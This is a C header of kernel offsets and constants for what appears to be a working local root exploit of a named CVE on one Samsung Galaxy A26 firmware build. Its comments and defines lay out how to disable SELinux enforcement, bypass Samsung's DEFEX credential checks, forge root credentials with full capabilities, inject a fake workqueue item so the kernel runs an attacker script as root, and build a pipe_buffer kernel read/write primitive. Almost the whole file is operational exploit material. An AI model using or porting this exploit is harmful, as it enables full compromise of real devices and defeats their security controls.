/*
 * offsets.h -- kernel offsets and per-device constants for the CVE-2026-98260
 * payload.  Everything in this file is specific to ONE kernel build; the
 * payload logic in timer.c is generic.
 *
 * Device: Samsung Galaxy A26 5G (A266M), Exynos 1380
 * Build : A266MUBUCDZJ5
 * Kernel: 6.6.127-android15-8-p387de85-abogkiA266MUBUCDZJ5-4k
 *
 * Derived from the device's kernel image (IKCONFIG + embedded BTF +
 * vmlinux-to-elf symtab + disasm).  To port to another kernel, re-derive
 * each group:
 *   - *_STATIC   unslid (link-time) symbol addresses from the symbol table
 *   - *_SITE     kmem_cache_alloc return addresses (matched in the kmem
 *                trace against site_static + slide; slide is 64KB-granular)
 *   - *_LOW21    the low 21 bits of a site, for the trace record match
 *   - *_OFF      struct field offsets (BTF / disasm verified)
 *   - *_ALLOC / *_BYTES / *_REQ  kmem_cache object sizes
 */
#ifndef OFFSETS_H
#define OFFSETS_H

/* Page-size assumption: the linear-map pfn math and the order-1 reclaim
 * channel both hard-code 4 KB pages.  16 KB-page devices need a port. */
#define PAGE 4096UL

/* do_timer_create+0xa8, return address of the
 * kmem_cache_alloc(posix_timers_cache, GFP_KERNEL|__GFP_ZERO) call. */
#define STATIC_TIMER_SITE 0xffffffc0801969f4ULL
#define TIMER_SITE_LOW21 0x1969f4ULL
/* posix_timers_cache object: sizeof(struct k_itimer) on this build.
 * The cache has no SLAB_HWCACHE_ALIGN, so bytes_req == bytes_alloc. */
#define TIMER_ALLOC 0x108ULL

/* cred_jar: sizeof(struct cred) (184) and the HWCACHE_ALIGN bytes_alloc. */
#define CRED_REQ 0xb8ULL
#define CRED_ALLOC 0xc0ULL

/* Link-time addresses (symtab) and BTF field offsets. */
#define SELINUX_STATE_STATIC 0xffffffc08241d440ULL
#define PANIC_ON_WARN_STATIC 0xffffffc0821cac0cULL

/*
 * The rb_erase zero-plant aimed at selinux_state: writing 8 zero bytes at
 * SELINUX_STATE_STATIC itself would clear "initialized" (+1) with it, and
 * the kernel then treats every SID as "before initial load_policy":
 * getpeercon() fails with EINVAL, all property sets get
 * PROP_ERROR_PERMISSION_DENIED, system_server dies on its next property
 * set and the softdog eventually panics the phone -- exactly the crash
 * loop of the first three app runs.
 *
 * Instead aim the 8-byte zero at selinux_state-7: the window covers the
 * tail bytes of the idle avc_latest_notif_update.notif_lock at -8 (4-byte
 * qspinlock + padding -- zeroing is a no-op while uncontended), plus
 * padding, plus enforcing itself.  initialized stays 1.
 */
#define SELINUX_ENFORCE_ZAP (SELINUX_STATE_STATIC - 7ULL)

/*
 * workqueue UMH injection (fusion-s24u install_workqueue_umh_root, ported
 * to this 6.6 kernel's offsets).  A fake work_struct whose func is
 * call_usermodehelper_exec_work is linked into the idle system_unbound_wq
 * pool worklist; the kernel then spawns our helper as a legitimate root
 * usermodehelper, which sidesteps Samsung DEFEX entirely (no cred forgery
 * for it to catch).  Offsets verified against vmlinux.elf BTF:
 *   wq->dfl_pwq 0xb0
 *   pwq->pool 0x00, pwq->wq 0x08, pwq->work_color 0x10 (dword+16),
 *   pwq->nr_in_flight 0x1c+4*color, pwq->nr_active 0x5c, max_active 0x60
 *   pool->worklist 0x28, pool->nr_idle 0x3c
 *   work->data 0x00 (pwq|color<<4|5), work->entry 0x08, work->func 0x18
 */
#define SYSTEM_UNBOUND_WQ_STATIC 0xffffffc0821cac60ULL
#define UMH_EXEC_WORK_STATIC 0xffffffc0800d1a44ULL
#define WQ_DFL_PWQ_OFF 0xb0
#define PWQ_POOL_OFF 0x00
#define PWQ_WQ_OFF 0x08
#define PWQ_WORK_COLOR_OFF 0x10
#define PWQ_REFCNT_OFF 0x18
#define PWQ_NR_IN_FLIGHT_OFF 0x1c
#define PWQ_NR_ACTIVE_OFF 0x5c
#define PWQ_MAX_ACTIVE_OFF 0x60
#define POOL_WORKLIST_OFF 0x28
#define WORK_DATA_OFF 0x00
#define WORK_ENTRY_OFF 0x08
#define WORK_FUNC_OFF 0x18
/*
 * subprocess_info / completion layouts (fusion-s24u root.c, layout matches
 * this kernel's struct subprocess_info: work(48) complete path argv envp
 * wait retval init cleanup data).
 */
struct umh_completion
{
    unsigned done;
    unsigned pad0;
    unsigned lock;
    unsigned pad1;
    unsigned long long next;
    unsigned long long prev;
};
struct umh_kernel_data
{
    struct umh_completion completion; /* 32 */
    char path[256];                  /* the helper binary to exec */
    char arg[16];                    /* "--umh" */
    char uid[16];                    /* decimal client uid */
    unsigned long long argv[4];
    unsigned long long envp[1];
};
struct umh_subprocess_info
{
    unsigned char work[48]; /* work_struct: data/entry/func */
    unsigned long long complete;
    unsigned long long path;
    unsigned long long argv;
    unsigned long long envp;
    int wait;
    int retval;
    unsigned long long init;
    unsigned long long cleanup;
    unsigned long long data;
};
#define ROOT_UMH_WORK_OFF 0x400  /* fake work_struct inside the reclaimed page */
#define ROOT_UMH_DATA_OFF 0x800  /* umh_kernel_data inside the reclaimed page */
#define ROOT_UMH_PWQ_OFF 0xa00   /* fake pool_workqueue inside the page */
/*
 * The UMH helper runs /system/bin/sh on a script: the usermodehelper exec
 * must target a system-signed binary (a directly exec'ed helper from
 * /data/local/tmp can be killed by KDP/DEFEX before its first
 * instruction), while the script does the /system/bin/logcat bind-mount
 * KDP trick and the ksud late-load itself (BuSung umh_action.sh pattern).
 */
#define ROOT_UMH_PATH "/system/bin/sh"
#define ROOT_UMH_ARG "/data/local/tmp/samtimer/umh_action.sh"

/*
 * DEFEX credential-violation bypass: task_defex_check_creds() calls
 * get_task_creds(), which looks the task up in creds_fast_hash
 * (0xffffffc0824a1a70, .bss -- writable).  A NULL bucket entry makes
 * get_task_creds return stored uid 0, which matches the forged uid 0, so
 * check_creds returns 0 (no violation) via the +0x740 path.
 * creds_hash is an 8-byte pointer array indexed directly by pid when
 * pid <= 0x8000.
 */
#define CREDS_FAST_HASH_STATIC 0xffffffc0824a1a70ULL

/* cred field offsets (6.6 layout: 8-byte usage, uid at +8). */
#define CRED_UID_OFF 0x8ULL
#define CRED_EUID_OFF 0x18ULL
#define CRED_SUID_OFF 0x10ULL
/* securebits: clearing it drops Android's SECURE_NOROOT, so an euid=0
 * exec grants the bounding-set capabilities again. */
#define CRED_SECUREBITS_OFF 0x28ULL
/* Only capability/selinux/integrity are built in and only SELinux wants a
 * cred blob, so lsm_set_blob_sizes() leaves its offset at 0. */
#define SELINUX_BLOB_OFF 0x0ULL
#define SELINUX_SID_KERNEL 1U
/* Full bounding set (CAP_LAST_CAP+1 bits). */
#define FULLCAP 0x1ffffffffffULL

/* 6.6 cred layout fields used by the fake-cred overlay. */
#define CRED_CAP_INH_OFF 0x30ULL
#define CRED_CAP_PRM_OFF 0x38ULL
#define CRED_CAP_EFF_OFF 0x40ULL
#define CRED_CAP_BSET_OFF 0x48ULL
#define CRED_CAP_AMB_OFF 0x50ULL
#define CRED_SECURITY_OFF 0x80ULL
#define CRED_USER_OFF 0x88ULL
#define CRED_USER_NS_OFF 0x90ULL
#define CRED_UCOUNTS_OFF 0x98ULL
#define CRED_GROUP_INFO_OFF 0xa0ULL

/* Link-time symbols for the fake cred's refcounted sub-objects. */
#define ROOT_USER_STATIC 0xffffffc0821ef0a0ULL
#define INIT_USER_NS_STATIC 0xffffffc0821eee10ULL
#define INIT_UCOUNTS_STATIC 0xffffffc0821f0b98ULL
#define INIT_GROUPS_STATIC 0xffffffc0821f0600ULL

/* task_struct::cred and dup_task_struct()'s task_struct_cachep call site. */
#define OFF_TASK_CRED 0x820ULL
#define TASK_ALLOC_LOW21 0xacc74ULL
#define TASK_ALLOC_BYTES 0x12c0ULL
/* Unslid call sites (from vmlinux.elf): prepare_creds' kmem_cache_alloc
 * return address and dup_task_struct's kmem_cache_alloc_node return
 * address.  The runtime slide is 64KB-granular, so sites are matched as
 * site_static + slide. */
#define CRED_SITE_STATIC 0xffffffc0800e499cULL
#define TASK_SITE_STATIC 0xffffffc0800acc74ULL

/*
 * posix-cpu-timer queue leftmosts inside task_struct (task+0x788/0x7A0/
 * 0x7B8 are the queue roots; the walk reads the leftmost first and skips
 * a queue whose leftmost is NULL -- verified in this vmlinux:
 * LDR X20,[X19,#0x788]; CBZ).  Zeroing these three makes a reap of a
 * failed-plant zombie safe; the roots are never dereferenced.
 */
#define OFF_TQ_LEFTMOST_0 0x788ULL
#define OFF_TQ_LEFTMOST_1 0x7A0ULL
#define OFF_TQ_LEFTMOST_2 0x7B8ULL

/*
 * task_struct::loginuid (sessionid at +0x8E4).  The zombie-repair probe
 * writes here and reads it back through /proc/<pid>/loginuid, which is
 * world-readable -- unlike panic_on_warn, which is root-only on Samsung
 * builds.  Verified in this vmlinux: proc_loginuid_read does
 * "LDR W3,[X0,#0x8E0]".
 */
#define OFF_TASK_LOGINUID 0x8e0ULL

/*
 * pipe_buffer kernel read/write primitive (RiosWesley/SamTimer design):
 * one timer plant repoints pipe->bufs (pipe_inode_info+0xa8) at a fake
 * pipe_buffer whose ->page is the vmemmap struct page of the target RAM
 * page.  read() then copies kernel memory to userspace, and a CAN_MERGE
 * write() merges into it.  Constants:
 *   ANON_PIPE_BUF_OPS_STATIC  anon_pipe_buf_ops link-time address
 *   VMEMMAP_BASE              vmemmap region base (VA_BITS=39 layout)
 *   STRUCT_PAGE_SIZE          sizeof(struct page) = 0x40
 *   MEMSTART_ADDR             physical DRAM base (Exynos 1380: 0x80000000)
 *   PIPE_INFO_BUF_OFF         pipe_inode_info::bufs
 *   PIPE_BUF_FAKE_OFF         where the fake pipe_buffer sits relative to
 *                             the rb node (buffer slot 1: pipe->tail == 1)
 */
#define ANON_PIPE_BUF_OPS_STATIC 0xffffffc0811d8ec8ULL
#define VMEMMAP_BASE 0xfffffffe00000000ULL
#define MEMSTART_ADDR 0x80000000ULL
#define STRUCT_PAGE_SIZE 0x40ULL
#define PIPE_INFO_BUF_OFF 0xa8ULL
#define PIPE_BUF_FAKE_OFF 0x28ULL

/*
 * Kernel-image physical layout: symbols in the kernel image (.data like
 * system_unbound_wq) are read through their linear-map alias, which needs
 * the physical load address of the (unslid) image; the KASLR slide is
 * added at use.  KERNEL_PHYS_LOAD is the boot loader's kernel load
 * address.  If a device differs, the umh dry run finds the right one from
 * KERNEL_PHYS_CANDIDATES by read-only validation (the wq pointer range
 * check and pwq->wq match) before anything is written.
 */
#define KERNEL_VA_BASE 0xffffffc080000000ULL
/* Initial A26 candidate; the umh dry run validates it before writing. */
#define KERNEL_PHYS_LOAD 0x80000000ULL
/* Unslid kernel phys-base candidates for the dry-run validation loop. */
#define KERNEL_PHYS_CANDIDATES \
    0x80000000ULL, 0xa8000000ULL, 0xa0000000ULL, 0x88000000ULL, \
    0x90000000ULL, 0xb0000000ULL

/*
 * worker_pool idle accounting, for the UMH injection's "pool must be
 * idle" check (structurally: worklist list_head at 0x28 occupies 0x28..
 * 0x38, then nr_workers / nr_idle ints; validated in the umh dry run).
 */
#define POOL_NR_WORKERS_OFF 0x38
#define POOL_NR_IDLE_OFF 0x3c

#endif /* OFFSETS_H */
